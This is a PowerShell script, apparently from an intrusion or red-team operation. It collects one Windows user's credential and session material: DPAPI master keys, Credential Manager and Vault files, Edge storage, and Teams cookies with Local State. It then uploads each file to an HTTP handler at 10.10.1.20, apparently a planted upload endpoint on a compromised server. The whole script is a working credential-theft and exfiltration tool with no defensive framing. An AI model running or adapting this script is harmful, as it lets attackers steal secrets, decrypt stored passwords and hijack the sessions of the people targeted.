$ErrorActionPreference='Continue'
$W='ws07'; $U='l.mansour'; $R="C:\Users\$U"; $P='C:\Temp\push2'; New-Item -ItemType Directory -Force $P | Out-Null
$wc=New-Object Net.WebClient
$sid=(Get-ChildItem -Force "$R\AppData\Roaming\Microsoft\Protect" -EA 0 | Where-Object {$_.Name -like 'S-1-5*'} | Select-Object -First 1).Name
"USER=$U SID=$sid"
$pairs=@()
if($sid){ $pairs += ,@("$R\AppData\Roaming\Microsoft\Protect\$sid","protect/$sid") }
$pairs += ,@("$R\AppData\Local\Microsoft\Credentials","cred_local")
$pairs += ,@("$R\AppData\Roaming\Microsoft\Credentials","cred_roam")
$pairs += ,@("$R\AppData\Local\Microsoft\Windows\UsrClass.dat","UsrClass.dat")
$pairs += ,@("$R\AppData\Local\Microsoft\Vault","vault")
$pairs += ,@("$R\AppData\Local\Microsoft\IdentityCache","identitycache")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Default\Local Storage","edge/LocalStorage")
$pairs += ,@("$R\AppData\Local\Microsoft\Edge\User Data\Default\Sync Data","edge/SyncData")
$pairs += ,@("$R\AppData\Local\Packages\MSTeams_8wekyb3d8bbwe\LocalCache\Microsoft\MSTeams\EBWebView\Default\Cookies","teams/Cookies")
$pairs += ,@("$R\AppData\Local\Packages\MSTeams_8wekyb3d8bbwe\LocalCache\Microsoft\MSTeams\EBWebView\Local State","teams/LocalState")
foreach($pr in $pairs){
  $src=$pr[0]; $tag=$pr[1]
  if(!(Test-Path -LiteralPath $src)){ continue }
  $files=@()
  if((Get-Item -LiteralPath $src -Force) -is [System.IO.DirectoryInfo]){ $files=Get-ChildItem -LiteralPath $src -Recurse -File -Force -EA 0 } else { $files=@(Get-Item -LiteralPath $src -Force) }
  foreach($f in $files){
    $rel=($f.FullName.Substring($R.Length+1)) -replace '\\','__' -replace ' ','_'
    $n="i237_$W" + '__' + $rel
    if($n.Length -gt 180){ $n=$n.Substring(0,180) }
    $t=Join-Path $P $n
    $ok=$false
    try { [IO.File]::WriteAllBytes($t,[IO.File]::ReadAllBytes($f.FullName)); $ok=$true } catch { try { & cmd.exe /c "copy /b /y `"$($f.FullName)`" `"$t`"" 2>&1 | Out-Null; if((Get-Item $t -EA 0).Length -gt 0){$ok=$true} } catch {} }
    if($ok){ try { $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n,$t) | Out-Null; "UP $((Get-Item $t).Length) $n" } catch { "UPERR $($_.Exception.Message) $n" } } else { "COPYFAIL $rel" }
  }
}
"=== END"
